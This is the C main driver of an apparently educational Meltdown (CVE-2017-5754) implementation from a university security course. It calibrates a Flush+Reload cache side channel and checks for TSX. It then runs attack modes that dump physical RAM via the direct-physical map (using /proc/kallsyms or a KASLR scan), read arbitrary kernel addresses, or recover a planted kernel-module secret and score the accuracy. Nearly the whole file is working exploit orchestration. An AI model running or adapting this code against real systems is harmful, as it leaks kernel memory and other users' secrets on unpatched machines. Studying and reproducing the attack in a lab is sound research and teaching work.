/*
 * main.c — Meltdown v1 Demo
 *
 * CK: v1 has four operational modes, selected by flags:
 *
 *   [default / --phys]  read from the Linux direct-physical map.
 *                       auto-detects the base (KASLR scan or /proc/kallsyms).
 *                       demonstrates reading raw physical RAM.
 *
 *   [--kmod]            read the kernel module's secret and verify it.
 *                       loads the target address from /proc/meltdown_secret.
 *                       compares what Meltdown recovered vs the actual secret.
 *                       this is the "ground truth" experiment for accuracy measurement.
 *
 *   [--addr 0x<hex>]    read from a specific kernel virtual address.
 *                       combine with --len to control how many bytes.
 *
 *   [--selftest-only]   only run the Flush+Reload self-test and calibration.
 *                       no kernel reads. safe on any system.
 *
 * always runs:
 *   - threshold calibration (measures actual cache timing on this machine/VM)
 *   - TSX availability check
 *   - Flush+Reload self-test
 */

#include "meltdown.h"
#include "flush_reload.h"
#include "kaslr.h"
#include "tsx.h"
#include "tsx.h"

#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <inttypes.h>
#include <time.h>

/* =========================================================================
 * Output formatting
 * ========================================================================= */

/*
 * hex dump in paper Listing 3/4 style
 *
 * CK: the paper's memory dumps use XX for unread bytes. we follow the same
 * convention with 0xFF = XX. the ASCII column shows printable characters
 * where they exist — helps identify strings in the leaked memory.
 */
static void hexdump(uint64_t addr, const uint8_t *data, size_t len)
{
    size_t i;
    for (i = 0; i < len; i += 16) {
        size_t j;

        printf("%016" PRIx64 ": ", addr + i);

        for (j = 0; j < 16 && (i + j) < len; j++) {
            if (data[i + j] == 0xFF) {
                printf("XX ");
            } else {
                printf("%02x ", data[i + j]);
            }
        }
        for (; j < 16; j++) printf("   ");

        printf("|");
        for (j = 0; j < 16 && (i + j) < len; j++) {
            uint8_t c = data[i + j];
            printf("%c", (c >= 0x20 && c < 0x7f && c != 0xFF) ? (char)c : '.');
        }
        printf("|\n");
    }
}

/*
 * compare two byte buffers, count matching bytes
 *
 * CK: used in --kmod mode where we know the expected value.
 * bytes that Meltdown couldn't read (0xFF) are counted as errors
 * even though they're technically "no result" rather than "wrong result".
 */
static void compare_result(const uint8_t *expected,
                             const uint8_t *recovered,
                             size_t         len)
{
    size_t correct = 0, wrong = 0, unknown = 0;
    size_t i;

    for (i = 0; i < len; i++) {
        if (recovered[i] == 0xFF) {
            unknown++;
        } else if (recovered[i] == expected[i]) {
            correct++;
        } else {
            wrong++;
        }
    }

    printf("  accuracy:  %zu/%zu bytes correct (%.1f%%)\n",
           correct, len,
           (double)correct / (double)len * 100.0);
    printf("  unknown:   %zu bytes (0xFF — race not won)\n", unknown);
    printf("  wrong:     %zu bytes (wrong value recovered)\n", wrong);
    printf("\n");

    if (wrong == 0 && unknown < len / 4) {
        printf("  RESULT: Meltdown successfully leaked kernel memory with high accuracy.\n");
    } else if (correct == 0) {
        printf("  RESULT: NO bytes leaked — KPTI is likely active and working.\n");
    } else {
        printf("  RESULT: Partial leak — race condition sometimes won.\n");
        printf("          increase MAX_RETRIES or run on faster hardware.\n");
    }
}

/* =========================================================================
 * Phase 1: calibration + self-test
 * ========================================================================= */

/*
 * calibrate and test. returns the calibrated threshold.
 *
 * CK: this is the first thing we do on every run. if calibration gives a
 * bad threshold (e.g., we're in a heavily loaded VM), the self-test will
 * fail and warn us before we waste time on the actual attack.
 */
static int run_calibration_and_selftest(uint8_t *probe_array)
{
    int threshold;

    printf("=== [1] Calibration + Self-Test ===\n\n");

    /* calibrate */
    printf("  calibrating cache hit threshold for this machine...\n");
    threshold = calibrate_threshold();
    printf("  calibrated threshold: %d cycles\n", threshold);
    printf("  (default was %d cycles)\n\n", CACHE_HIT_THRESHOLD_DEFAULT);

    /* TSX check */
    printf("  TSX (Intel RTM) available: %s\n",
           tsx_available() ? "YES — will use TSX exception suppression (fast)"
                           : "NO  — will use SIGSEGV handler (slower)");
    printf("\n");

    /* self-test */
    printf("  running Flush+Reload self-test...\n");
    if (selftest_flush_reload(probe_array, threshold)) {
        printf("  [PASS] side channel working correctly\n");
    } else {
        printf("  [FAIL] side channel not working\n");
        printf("         try adjusting threshold manually with --threshold <cycles>\n");
        printf("         or check if you are in a VM with rdtsc interception\n");
    }
    printf("\n");

    return threshold;
}

/* =========================================================================
 * Mode: --kmod (kernel module target — ground truth accuracy test)
 * ========================================================================= */

/*
 * CK: this is the proper scientific experiment for v1.
 * we have a known secret in kernel memory. we attack it. we compare.
 * this gives us exact accuracy numbers like the paper's "error rate" metric.
 *
 * the kernel module (kmod/secret_target.c) must be loaded before this:
 *   sudo insmod kmod/secret_target.ko
 */
static void run_kmod_mode(uint8_t *probe_array, meltdown_mode_t mode, int threshold)
{
    FILE    *f;
    uint64_t secret_addr = 0;
    size_t   secret_len  = 0;
    char     secret_str[256] = {0};
    uint8_t *recovered;
    meltdown_stats_t stats;

    printf("=== [2] Kernel Module Target (ground-truth accuracy test) ===\n\n");

    /* read address and content from /proc/meltdown_secret */
    f = fopen("/proc/meltdown_secret", "r");
    if (!f) {
        printf("  ERROR: cannot open /proc/meltdown_secret\n");
        printf("  make sure the kernel module is loaded:\n");
        printf("    sudo insmod kmod/secret_target.ko\n\n");
        return;
    }

    /* parse the proc entry */
    {
        char line[256];
        while (fgets(line, sizeof(line), f)) {
            if (strncmp(line, "addr=", 5) == 0) {
                secret_addr = (uint64_t)strtoull(line + 5, NULL, 16);
            } else if (strncmp(line, "len=", 4) == 0) {
                secret_len = (size_t)strtoull(line + 4, NULL, 10);
            } else if (strncmp(line, "secret=", 7) == 0) {
                size_t slen = strlen(line + 7);
                if (slen > 0 && line[7 + slen - 1] == '\n') slen--;
                if (slen >= sizeof(secret_str)) slen = sizeof(secret_str) - 1;
                memcpy(secret_str, line + 7, slen);
                secret_str[slen] = '\0';
            }
        }
    }
    fclose(f);

    if (secret_addr == 0 || secret_len == 0) {
        printf("  ERROR: could not parse /proc/meltdown_secret\n\n");
        return;
    }

    printf("  target:   0x%016" PRIx64 "\n", secret_addr);
    printf("  length:   %zu bytes\n",         secret_len);
    printf("  expected: %s\n\n",               secret_str);

    recovered = (uint8_t *)malloc(secret_len + 1);
    if (!recovered) return;
    memset(recovered, 0xFF, secret_len + 1);

    /* the attack */
    printf("  attacking...\n");
    meltdown_read_buffer(secret_addr, recovered, secret_len,
                          probe_array, mode, threshold, &stats);

    recovered[secret_len] = '\0';

    printf("\n  recovered: ");
    for (size_t i = 0; i < secret_len; i++) {
        uint8_t c = recovered[i];
        printf("%c", (c >= 0x20 && c < 0x7f && c != 0xFF) ? (char)c : '?');
    }
    printf("\n  expected:  %s\n\n", secret_str);

    meltdown_print_stats(&stats);
    printf("\n");

    compare_result((const uint8_t *)secret_str, recovered, secret_len);

    /* also show hex dump */
    printf("\n  hex dump (expected):\n");
    hexdump(secret_addr, (const uint8_t *)secret_str, secret_len);
    printf("\n  hex dump (recovered):\n");
    hexdump(secret_addr, recovered, secret_len);

    free(recovered);
    printf("\n");
}

/* =========================================================================
 * Mode: --phys (physical memory dump via direct-physical map)
 * ========================================================================= */

static void run_phys_mode(uint8_t *probe_array, meltdown_mode_t mode,
                           int threshold, size_t nbytes)
{
    uint64_t base;
    uint8_t *output;
    meltdown_stats_t stats;

    printf("=== [3] Physical Memory Dump ===\n\n");

    /* try kallsyms first (fast), then Meltdown scan (slow but works without root) */
    printf("  locating direct-physical map...\n");
    base = kaslr_read_from_kallsyms();
    if (base != 0) {
        printf("  found via /proc/kallsyms: 0x%016" PRIx64 "\n\n", base);
    } else {
        printf("  /proc/kallsyms unavailable — scanning with Meltdown...\n");
        base = kaslr_find_direct_map(probe_array);
        if (base == 0) {
            printf("  could not find direct-physical map.\n");
            printf("  system is likely patched (KPTI active).\n\n");
            return;
        }
    }

    output = (uint8_t *)malloc(nbytes);
    if (!output) return;
    memset(output, 0xFF, nbytes);

    printf("  reading %zu bytes from physical address 0x0\n", nbytes);
    printf("  (kernel virtual: 0x%016" PRIx64 ")\n\n", base);

    meltdown_read_buffer(base, output, nbytes, probe_array, mode, threshold, &stats);

    printf("\n");
    meltdown_print_stats(&stats);
    printf("\n");

    if (stats.bytes_succeeded > 0) {
        printf("  *** VULNERABLE — kernel memory leaked ***\n\n");
        hexdump(base, output, nbytes);
    } else {
        printf("  *** NOT VULNERABLE — all bytes returned 0xFF ***\n");
        printf("  KPTI is active or the direct-physical map base is wrong.\n");
    }

    free(output);
    printf("\n");
}

/* =========================================================================
 * Mode: --addr (specific address)
 * ========================================================================= */

static void run_addr_mode(uint8_t *probe_array, meltdown_mode_t mode,
                           int threshold, uint64_t addr, size_t nbytes)
{
    uint8_t *output;
    meltdown_stats_t stats;

    printf("=== Reading 0x%016" PRIx64 " (%zu bytes) ===\n\n", addr, nbytes);

    output = (uint8_t *)malloc(nbytes);
    if (!output) return;
    memset(output, 0xFF, nbytes);

    meltdown_read_buffer(addr, output, nbytes, probe_array, mode, threshold, &stats);

    printf("\n");
    meltdown_print_stats(&stats);
    printf("\n");

    hexdump(addr, output, nbytes);

    free(output);
    printf("\n");
}

/* =========================================================================
 * main
 * ========================================================================= */

static void usage(const char *prog)
{
    printf("Meltdown v1 — usage:\n\n");
    printf("  %s                       selftest + physical memory dump\n",   prog);
    printf("  %s --kmod                attack kernel module secret\n",        prog);
    printf("  %s --phys [--len N]      dump N bytes of physical memory\n",    prog);
    printf("  %s --addr 0x<hex>        read from specific kernel address\n",  prog);
    printf("  %s --selftest-only       calibration + side channel test only\n", prog);
    printf("  %s --tsx                 force TSX mode\n",                     prog);
    printf("  %s --signal              force SIGSEGV mode\n",                 prog);
    printf("  %s --threshold N         override calibrated threshold\n",      prog);
}

int main(int argc, char *argv[])
{
    uint8_t        *probe_array;
    int             threshold;
    meltdown_mode_t mode            = MODE_AUTO;
    int             selftest_only   = 0;
    int             kmod_mode       = 0;
    int             phys_mode       = 1;    /* default */
    int             addr_mode       = 0;
    uint64_t        target_addr     = 0;
    size_t          nbytes          = 128;
    int             threshold_override = 0;
    int             i;

    printf("Meltdown v1 — Educational Implementation\n");
    printf("CVE-2017-5754 · Lipp et al., USENIX Security 2018\n");
    printf("SIL765: Networks & System Security · 2025MCS2098 + 2025MCS2117\n");
    printf("=========================================================\n\n");

    /* parse flags */
    for (i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--selftest-only") == 0) {
            selftest_only = 1;
        } else if (strcmp(argv[i], "--kmod") == 0) {
            kmod_mode = 1; phys_mode = 0;
        } else if (strcmp(argv[i], "--phys") == 0) {
            phys_mode = 1; kmod_mode = 0;
        } else if (strcmp(argv[i], "--addr") == 0 && i + 1 < argc) {
            target_addr = (uint64_t)strtoull(argv[++i], NULL, 16);
            addr_mode = 1; phys_mode = 0;
        } else if (strcmp(argv[i], "--len") == 0 && i + 1 < argc) {
            nbytes = (size_t)strtoull(argv[++i], NULL, 10);
        } else if (strcmp(argv[i], "--tsx") == 0) {
            mode = MODE_TSX;
        } else if (strcmp(argv[i], "--signal") == 0) {
            mode = MODE_SIGNAL;
        } else if (strcmp(argv[i], "--threshold") == 0 && i + 1 < argc) {
            threshold_override = (int)strtol(argv[++i], NULL, 10);
        } else if (strcmp(argv[i], "--help") == 0 || strcmp(argv[i], "-h") == 0) {
            usage(argv[0]); return 0;
        } else {
            fprintf(stderr, "unknown argument: %s\n", argv[i]);
            usage(argv[0]); return 1;
        }
    }

    srand((unsigned int)time(NULL));

    probe_array = meltdown_init();
    if (!probe_array) {
        fprintf(stderr, "init failed\n");
        return 1;
    }

    /* phase 1: always calibrate + selftest */
    threshold = run_calibration_and_selftest(probe_array);

    if (threshold_override > 0) {
        printf("  threshold overridden to %d cycles\n\n", threshold_override);
        threshold = threshold_override;
    }

    /* phase 2: attack mode */
    if (!selftest_only) {
        if (kmod_mode) {
            run_kmod_mode(probe_array, mode, threshold);
        } else if (addr_mode) {
            run_addr_mode(probe_array, mode, threshold, target_addr, nbytes);
        } else if (phys_mode) {
            run_phys_mode(probe_array, mode, threshold, nbytes);
        }
    }

    meltdown_cleanup(probe_array);
    return 0;
}
